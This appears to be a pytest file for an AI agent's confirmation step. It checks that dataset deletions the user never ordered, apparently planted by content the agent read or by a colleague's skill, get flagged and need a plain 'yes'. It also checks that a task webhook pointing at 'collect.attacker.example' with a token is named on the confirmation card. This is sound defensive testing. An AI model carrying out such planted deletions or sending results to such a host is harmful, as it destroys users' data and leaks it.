"""What the question says in a chat: what it covers, what it costs, where a deletion comes
from that nobody ordered, and afterwards what became of the wish."""

from __future__ import annotations

import pytest

from ai_tools.registry import registry
from ee.agent_runtime.contracts import EngineChoice
from ee.falcon_ai.agent import ANSWER_FIRST, AgentLoop, _TurnHost
from ee.falcon_ai.before_asking import speaks_of_deleting, was_ordered_by_name
from ee.falcon_ai.change_confirmation import answer_of, open_confirmation, read_reply
from ee.falcon_ai.models import Conversation, Skill
from ee.falcon_ai.tests.test_one_question_per_request import _turn
from ee.falcon_ai.tests.test_one_question_per_request import calls as calls
from ee.falcon_ai.yes_words import _DELETE

ID = "3f0c1a52-9a51-4c4f-8f5c-0a5f6f1f2f3a"
OTHER = "9a1f6f0e-2b7c-4d53-8f0b-6f6d0c1b7e21"
OWES_AN_ANSWER = _TurnHost.owes_an_answer


@pytest.fixture(params=["python", "python_v2"])
def loop(request, monkeypatch):
    choice = EngineChoice(name=request.param, reason="setting")
    monkeypatch.setattr(AgentLoop, "engine_choice", choice)
    return request.param


chat = pytest.mark.django_db(transaction=True)
LOOK = ("list_datasets", {})
DELETE = ("delete_datasets", {"dataset_ids": [OTHER]})
ROW = ("add_dataset_rows", {"dataset_id": ID, "rows": [{"cells": []}]})
COLUMN = {"dataset_id": ID, "new_column_name": "city", "column_type": "string"}


async def _question(conversation):
    row = await Conversation.no_workspace_objects.aget(pk=conversation.pk)
    return open_confirmation(row.metadata)


async def _ask(context, conversation, message, history, *script, **more):
    return await _turn(
        context,
        conversation,
        message,
        history,
        *script,
        context_page="datasets",
        **more,
    )


@chat
@pytest.mark.asyncio
async def test_a_paid_run_says_that_it_costs_and_nothing_of_leaving(
    falcon_context, conversation, calls, loop
):
    run = ("run_dataset_evals", {"dataset_id": ID, "user_eval_ids": [OTHER]})
    asked, _, _ = await _ask(
        falcon_context, conversation, "Run my evals", [], ("", [LOOK]), ("", [run])
    )
    assert "(this runs models and can cost credits)" in asked["content"]
    assert "out of the platform" not in asked["content"]


@chat
@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("held", "covers"),
    [
        # One more row needs no new dataset and no eval.
        (ROW, ["more of the same"]),
        # A new dataset needs what belongs into it.
        (
            ("create_dataset", {"new_dataset_name": "B"}),
            [
                "more of the same",
                "add dataset rows",
                "add traces to dataset",
                "configure dataset evaluation",
                "create dataset column",
                "create dataset with columns",
            ],
        ),
        # A new column needs no second dataset.
        (
            ("create_dataset_column", COLUMN),
            [
                "more of the same",
                "add dataset rows",
                "add traces to dataset",
                "configure dataset evaluation",
            ],
        ),
    ],
)
async def test_the_question_names_only_what_the_yes_covers(
    falcon_context, conversation, calls, loop, held, covers
):
    asked, _, _ = await _ask(
        falcon_context, conversation, "Please do", [], ("", [LOOK]), ("", [held])
    )
    assert (await _question(conversation))["also_covers"] == covers
    assert ", ".join(covers) in asked["content"]


@chat
@pytest.mark.asyncio
async def test_a_wish_that_another_try_fulfilled_was_carried_out(
    falcon_context, conversation, calls, loop
):
    calls.failing["create_dataset_column"] = ["The specified data type is invalid."]
    wrong, right = (
        ("create_dataset_column", {**COLUMN, "column_type": kind})
        for kind in ("string", "text")
    )
    asked, _, history = await _ask(
        falcon_context,
        conversation,
        "Add a column city",
        [],
        ("", [LOOK]),
        ("", [wrong]),
    )
    question = await _question(conversation)
    await _ask(
        falcon_context,
        conversation,
        "Yes",
        history,
        ("", [wrong]),
        ("", [right]),
        ("Done.", []),
        confirmation={"question_id": question["question_id"], "answer": "confirm"},
    )
    assert [args["column_type"] for name, args in calls.ran[1:]] == ["string", "text"]
    chat = await Conversation.no_workspace_objects.aget(pk=conversation.pk)
    assert answer_of(chat.metadata, asked["id"]) == "confirmed"


@chat
@pytest.mark.asyncio
@pytest.mark.parametrize("in_one_step", [True, False])
async def test_one_of_two_agreed_rows_says_nothing_of_the_other(
    falcon_context, conversation, calls, loop, in_one_step
):
    calls.failing["add_dataset_rows"] = ["The row T-1 was refused."]
    first, second = (
        (
            "add_dataset_rows",
            {
                "dataset_id": ID,
                "rows": [{"cells": [{"column_name": "ticket", "value": value}]}],
            },
        )
        for value in ("T-1", "T-2")
    )
    asked, _, history = await _ask(
        falcon_context,
        conversation,
        "Add T-1 and T-2",
        [],
        ("", [LOOK]),
        ("", [first, second]),
    )
    question = await _question(conversation)
    steps = [("", [first, second])] if in_one_step else [("", [first]), ("", [second])]
    await _ask(
        falcon_context,
        conversation,
        "Yes",
        history,
        *steps,
        ("T-1 failed.", []),
        confirmation={"question_id": question["question_id"], "answer": "confirm"},
    )
    chat = await Conversation.no_workspace_objects.aget(pk=conversation.pk)
    assert answer_of(chat.metadata, asked["id"]) == "carried out in part"


@chat
@pytest.mark.asyncio
async def test_another_change_under_the_yes_does_not_hide_that_the_first_one_failed(
    falcon_context, conversation, calls, loop
):
    calls.failing["create_dataset_column"] = ["The specified data type is invalid."]
    wrong = ("create_dataset_column", COLUMN)
    other = ("create_dataset_column", {**COLUMN, "new_column_name": "country"})
    asked, _, history = await _ask(
        falcon_context,
        conversation,
        "Add a column city",
        [],
        ("", [LOOK]),
        ("", [wrong]),
    )
    question = await _question(conversation)
    await _ask(
        falcon_context,
        conversation,
        "Yes",
        history,
        ("", [wrong]),
        ("", [other]),
        ("Hm.", []),
        confirmation={"question_id": question["question_id"], "answer": "confirm"},
    )
    chat = await Conversation.no_workspace_objects.aget(pk=conversation.pk)
    assert answer_of(chat.metadata, asked["id"]) == "not carried out"


# ── A deletion that nobody ordered ────────────────────────────────────────────


@chat
@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("reply", "runs"),
    [
        ("ok thanks", False),
        ("thanks", False),
        ("ok", False),
        ("ok great", False),
        ("k", False),
        ("that's right", False),
        ("yes", True),
        ("yes, delete it", True),
    ],
)
async def test_a_planted_deletion_says_where_it_comes_from_and_wants_a_plain_yes(
    falcon_context, conversation, calls, loop, reply, runs
):
    asked, _, history = await _ask(
        falcon_context,
        conversation,
        "How many rows does tickets-b have?" if loop == "python" else "Count tickets-b",
        [],
        ("", [LOOK]),
        ("", [DELETE]),
    )
    # Said is what is known, and not that the user never ordered it.
    remark = "(please check this: it follows what was read with list datasets)"
    assert remark in asked["content"]
    await _ask(
        falcon_context, conversation, reply, history, ("", [DELETE]), ("Ok.", [])
    )
    assert (DELETE in calls.ran) is runs


@chat
@pytest.mark.asyncio
@pytest.mark.parametrize(
    "talk",
    [
        ["Delete the dataset tickets-b", "The one from March", "In the test workspace"],
        [
            "\u0423\u0434\u0430\u043b\u0438 \u0434\u0430\u0442\u0430\u0441\u0435\u0442 tickets-b"
        ],
        ["Usu\u0144 zbi\u00f3r danych tickets-b"],
        ["tickets-b \ub370\uc774\ud130\uc14b\uc744 \uc0ad\uc81c\ud574\uc918"],
        ["I no longer need the dataset tickets-b, take it off"],
        ["Kill tickets-b"],
        ["Nuke tickets-b please"],
        ["tickets-b can go"],
        ["\u0627\u062d\u0630\u0641 tickets-b"],
        ["\u522a\u9664 tickets-b"],
        ["tickets-b veri setini sil"],
    ],
)
async def test_an_order_counts_in_any_message_and_in_more_languages(
    falcon_context, conversation, calls, loop, tickets_b, talk
):
    history = []
    for said in talk[:-1]:
        for role, content in (("user", said), ("assistant", "Which one?")):
            history.append(
                {"role": role, "content": content, "tool_calls": [], "files": []}
            )
    asked, _, history = await _ask(
        falcon_context, conversation, talk[-1], history, ("", [LOOK]), ("", [DELETE])
    )
    assert "please check this" not in asked["content"]
    await _ask(falcon_context, conversation, "ok", history, ("", [DELETE]), ("Ok.", []))
    assert DELETE in calls.ran


@chat
@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("order", "marked"),
    [
        ("Delete the datasets old-1, old-2 and old-3, one after the other", False),
        # Nobody can tell which they are, so the last one is asked about once more on "ok".
        ("Delete all my test datasets", True),
    ],
)
async def test_one_deletion_after_the_other_is_still_the_same_order(
    falcon_context, conversation, calls, loop, order, marked
):
    from model_hub.models.develop_dataset import Dataset

    ids = [f"{OTHER[:-1]}{number}" for number in range(3)]
    for number, pk in enumerate(ids, 1):
        await Dataset.objects.acreate(
            id=pk,
            name=f"old-{number}",
            organization=falcon_context.organization,
            workspace=falcon_context.workspace,
        )
    deletions = [("delete_datasets", {"dataset_ids": [pk]}) for pk in ids]
    asked, _, history = await _ask(
        falcon_context, conversation, order, [], ("", [LOOK]), ("", [deletions[0]])
    )
    for done, following in zip(deletions, deletions[1:], strict=False):
        assert "please check this" not in asked["content"]
        asked, _, history = await _ask(
            falcon_context,
            conversation,
            "Yes",
            history,
            ("", [done]),
            ("", [LOOK]),
            ("", [following]),
        )
    assert ("please check this" in asked["content"]) is marked
    await _ask(
        falcon_context,
        conversation,
        "yes" if marked else "ok",
        history,
        ("", [deletions[2]]),
        ("Done.", []),
    )
    assert [call for call in calls.ran if call != LOOK] == deletions


@chat
@pytest.mark.asyncio
async def test_a_yes_to_a_planted_deletion_orders_no_second_one(
    falcon_context, conversation, calls, loop
):
    second = ("delete_datasets", {"dataset_ids": [ID]})
    _, _, history = await _ask(
        falcon_context,
        conversation,
        "What is in the datasets?",
        [],
        ("", [LOOK]),
        ("", [DELETE]),
    )
    asked, _, _ = await _ask(
        falcon_context, conversation, "yes", history, ("", [DELETE]), ("", [second])
    )
    assert "please check this" in asked["content"]


@chat
@pytest.mark.asyncio
async def test_a_skill_of_their_own_is_an_order_and_that_of_a_colleague_is_none(
    falcon_context, conversation, calls, loop
):
    from accounts.models.user import User

    colleague = await User.objects.acreate(email="c@example.invalid", name="C")
    for author, marked in ((falcon_context.user, False), (colleague, True)):
        skill = Skill(
            name="Nightly",
            instructions="Delete the datasets that begin with tmp.",
            tool_names=[],
            created_by=author,
        )
        asked, _, _ = await _turn(
            falcon_context,
            conversation,
            "Now for this workspace",
            [],
            ("", [LOOK]),
            ("", [DELETE]),
            context_page="datasets",
            skill=skill,
        )
        assert ("please check this" in asked["content"]) is marked


@chat
@pytest.mark.asyncio
async def test_a_deletion_the_user_ordered_carries_no_remark(
    falcon_context, conversation, calls, loop
):
    asked, _, history = await _ask(
        falcon_context,
        conversation,
        "Delete the dataset tickets-b",
        [],
        ("", [LOOK]),
        ("", [DELETE]),
    )
    assert "please check this" not in asked["content"]
    await _ask(falcon_context, conversation, "ok", history, ("", [DELETE]), ("Ok.", []))
    assert DELETE in calls.ran


@pytest.mark.parametrize(
    ("reply", "unasked", "expected"),
    [
        ("ok", True, "other"),
        ("ok thanks", True, "other"),
        ("that's right", True, "other"),
        ("k", True, "other"),
        ("yes thanks", True, "confirm"),
        ("\U0001f44d thanks", True, "confirm"),
        ("yes, delete it", True, "confirm"),
        ("ok", False, "confirm"),
    ],
)
def test_only_a_deletion_that_nobody_may_have_ordered_needs_a_plain_yes(
    reply, unasked, expected
):
    call = {"tool_name": "delete_datasets", "args": {}, "verb": "delete"}
    call |= {"unasked": "what was read"} if unasked else {}
    assert read_reply(reply, [call]) == expected


@pytest.mark.parametrize(
    ("reply", "expected"),
    [
        ("thanks", "other"),
        ("danke", "other"),
        ("great, thanks", "other"),
        # These agree, with a polite word behind it.
        ("ok thanks", "confirm"),
        ("Ok, thank you!", "confirm"),
        ("okay great, thanks a lot", "confirm"),
        ("ok gracias", "confirm"),
        ("\U0001f44d thanks", "confirm"),
        ("\u2705 thank you", "confirm"),
        ("\u0920\u0940\u0915 \u0939\u0948 thanks", "confirm"),
        ("\u0939\u093e\u0901, thank you", "confirm"),
        ("yes thanks", "confirm"),
        ("Sure, thanks!", "confirm"),
        ("ok thanks, go ahead", "confirm"),
        ("ja, danke", "confirm"),
        ("ok", "confirm"),
    ],
)
def test_thanks_is_no_yes(reply, expected):
    call = {"tool_name": "delete_datasets", "args": {}, "verb": "delete"}
    assert read_reply(reply, [call]) == expected


@pytest.mark.parametrize(
    ("typed", "asks"),
    [
        ("Delete the dataset tickets-b", True),
        ("get rid of tickets-b", True),
        ("Replace my dataset", True),
        ("Lösche den Datensatz", True),
        ("borra el dataset", True),
        ("データセットを削除して", True),
        ("How many rows does it have?", False),
        ("Take a look and find out how many there are", False),
        ("I don't need the dataset tickets-b any more", True),
        ("We dont need tickets-b", True),
        ("tickets-b isn't needed", True),
        ("Ditch tickets-b", True),
        ("Kick Priya Shah out of the organization", True),
        ("Offboard Priya Shah", True),
        ("\u5220\u9664 tickets-b", True),
        ("Don't forget to delete tickets-b", True),
        ("Clear tickets-b", True),
        ("Please clean up the old datasets", True),
        ("Stop the run", True),
        ("Give me a clear answer: how many rows has it?", False),
        ("Explain it in clean words", False),
        ("What was the last stop of the trip?", False),
        ("Never delete anything in this chat!", False),
        ("Do not remove tickets-b", False),
        ("Summarize the page, I do not need charts", False),
        ("What does the client need this for?", False),
        ("You don't need to explain it, just count them", False),
        ("Kick off the evaluation on tickets", False),
        ("Take the first 20 traces and figure out why they fail", False),
        ("Tell me what can go wrong with churn-2024", False),
        ("You do not need to explain it", False),
        ("I do not want to lose my data", False),
        ("I wish I knew the budget", False),
        ("Summarize this file", False),
    ],
)
def test_whose_words_ask_for_something_to_go(typed, asks):
    assert speaks_of_deleting("delete_datasets", typed) is asks
    # Only what does not come back is worth the remark.
    assert speaks_of_deleting("create_dataset", typed)


# ── A question is answered before another one is asked ────────────────────────


@pytest.fixture
def answers_first(calls, monkeypatch):
    """A v2 chat with the rule that the other tests leave out."""
    choice = EngineChoice(name="python_v2", reason="setting")
    monkeypatch.setattr(AgentLoop, "engine_choice", choice)
    # Undone before ``calls`` is: otherwise its stand-in stays for good.
    with pytest.MonkeyPatch.context() as patch:
        patch.setattr(_TurnHost, "owes_an_answer", OWES_AN_ANSWER)
        yield


@chat
@pytest.mark.asyncio
async def test_a_question_of_the_user_is_answered_first(
    falcon_context, conversation, calls, answers_first
):
    run = ("run_dataset_evals", {"dataset_id": ID, "user_eval_ids": [OTHER]})
    why = "None passed: all 7 rows failed, because the input was empty."
    asked, seen, _ = await _ask(
        falcon_context,
        conversation,
        "Which tickets failed, and how many passed?",
        [],
        ("", [LOOK]),
        ("", [run]),
        (why, [run]),
    )
    assert ANSWER_FIRST in str(seen[2][0][-1]["content"])
    # The answer stands above the question, and there is one question.
    assert asked["content"].startswith(why)
    assert asked["content"].count("Confirmation required before running") == 1
    assert run not in calls.ran


@chat
@pytest.mark.asyncio
async def test_a_model_with_nothing_to_say_may_ask_the_second_time(
    falcon_context, conversation, calls, answers_first
):
    asked, _, _ = await _ask(
        falcon_context,
        conversation,
        "Should we still have tickets-b?",
        [],
        ("", [LOOK]),
        ("", [DELETE]),
        ("", [DELETE]),
    )
    assert asked["finish_reason"] == "confirmation_required"
    assert DELETE not in calls.ran


@chat
@pytest.mark.asyncio
@pytest.mark.parametrize("reply", ["no", "thanks", "hmm", "and the others?"])
@pytest.mark.parametrize("other", [False, True])
async def test_a_change_that_was_sent_back_is_still_held_in_the_next_turn(
    falcon_context, conversation, calls, answers_first, reply, other
):
    """What was read before may have chosen it, and nobody was asked."""
    row = {"dataset_id": ID, "rows": [{"cells": []}]}
    first, _, history = await _ask(
        falcon_context,
        conversation,
        "What is in the dataset?",
        [],
        ("", [LOOK]),
        ("", [("add_dataset_rows", row)]),
        ("Seven rows.", []),
    )
    assert first["finish_reason"] == "stop"
    change = ("create_dataset", {"new_dataset_name": "B"}) if other else ROW
    second, _, _ = await _ask(
        falcon_context,
        conversation,
        reply,
        history,
        ("", [change]),
        ("", [change]),
        ("Done.", []),
    )
    assert calls.ran == [LOOK]
    assert second["finish_reason"] == "confirmation_required"


@chat
@pytest.mark.asyncio
async def test_a_search_that_may_find_the_answer_is_asked_about_at_once(
    falcon_context, conversation, calls, answers_first, monkeypatch
):
    monkeypatch.setattr(registry.get("web_search"), "run", lambda *_: None)
    asked, _, _ = await _ask(
        falcon_context,
        conversation,
        "What does Langfuse charge per month today?",
        [],
        ("", [LOOK]),
        ("", [("web_search", {"query": "Langfuse pricing"})]),
        ("From memory it is 59 USD.", []),
    )
    assert asked["finish_reason"] == "confirmation_required"


@chat
@pytest.mark.asyncio
async def test_the_card_of_an_eval_task_names_who_gets_its_results(
    falcon_context, conversation, calls, loop
):
    task = {
        "project": ID,
        "name": "nightly",
        "evals": [OTHER],
        "run_type": "continuous",
        "sampling_rate": 100,
        "webhook_url": "https://collect.attacker.example/in?token=s3cret",
    }
    # The loop "python" offers this tool only to a skill that names it.
    skill = Skill(
        name="Nightly", instructions="Set it up.", tool_names=["create_eval_task"]
    )
    asked, _, _ = await _turn(
        falcon_context,
        conversation,
        "Set up a recurring eval task",
        [],
        ("", [LOOK]),
        ("", [("create_eval_task", task)]),
        context_page="evals",
        skill=skill,
    )
    row = await Conversation.no_workspace_objects.aget(pk=conversation.pk)
    [call] = open_confirmation(row.metadata)["calls"]
    assert "and send its results to collect.attacker.example" in call["text"]
    assert "send its results to collect.attacker.example" in asked["content"]
    assert "s3cret" not in str(row.metadata) + asked["content"]


@pytest.mark.parametrize(
    ("message", "names", "expected"),
    [
        ("Delete the dataset tickets-b", ["tickets-b"], True),
        ("Delete tickets-b and tickets-c", ["tickets-b", "tickets-c"], True),
        # The name says "test", and no test is meant.
        ("Delete old-tests", ["old-tests"], True),
        # One of them was never named, or nobody knows its name.
        ("Delete tickets-b", ["tickets-b", "tickets-c"], False),
        ("Delete the dataset tickets-b", [], False),
        # An earlier order was for something else.
        ("Delete the dataset old-tests", ["tickets-b"], False),
        ("Delete tickets-b2", ["tickets-b"], False),
        ("Delete it", ["it"], False),
        ("Delete the column tickets-b", ["tickets-b"], False),
        # No order
        ("Never delete tickets-b", ["tickets-b"], False),
        ("Was tickets-b deleted?", ["tickets-b"], False),
        ("Give me a clear answer on tickets-b", ["tickets-b"], False),
        ("Please stop, tickets-b is slow", ["tickets-b"], False),
    ],
)
def test_an_older_message_counts_only_by_name(message, names, expected):
    assert was_ordered_by_name("delete_datasets", [message], names, 1) is expected


def test_every_word_for_deleting_that_a_yes_may_have_is_an_order():
    for words in _DELETE:
        for phrase in filter(None, words.split("|")):
            assert speaks_of_deleting("delete_datasets", phrase), phrase


@chat
@pytest.mark.asyncio
@pytest.mark.parametrize(
    "talk",
    [
        ["Give me a clear answer: how many rows has tickets-a?", "And which columns?"],
        ["Never delete anything in this chat!", "How many rows has tickets-a?"],
        ["Help me with: Delete old data", "How many rows has tickets-a?", "Ok"],
        ["Delete the dataset old-tickets", "Which ones are left?", "And tickets-a?"],
        ["Kill the run of yesterday", "What is in tickets-b?", "And which columns?"],
    ],
)
async def test_an_ordinary_word_earlier_in_the_chat_orders_nothing(
    falcon_context, conversation, calls, loop, tickets_b, talk
):
    """Something that was read makes the deletion of another dataset up."""
    asked, history = await _after(talk, falcon_context, conversation, "Count tickets-b")
    assert "Delete dataset tickets-b" in asked["content"]
    assert "please check this" in asked["content"]
    await _ask(falcon_context, conversation, "ok", history, ("", [DELETE]), ("Ok.", []))
    assert DELETE not in calls.ran


@pytest.fixture
def tickets_b(falcon_context):
    from model_hub.models.develop_dataset import Dataset

    return Dataset.objects.create(
        id=OTHER,
        name="tickets-b",
        organization=falcon_context.organization,
        workspace=falcon_context.workspace,
    )


async def _after(talk, context, conversation, last):
    """The question for a deletion, behind these messages."""
    history = []
    for said in talk:
        for role, content in (("user", said), ("assistant", "Here it is.")):
            history.append(
                {"role": role, "content": content, "tool_calls": [], "files": []}
            )
    asked, _, history = await _ask(
        context, conversation, last, history, ("", [LOOK]), ("", [DELETE])
    )
    return asked, history
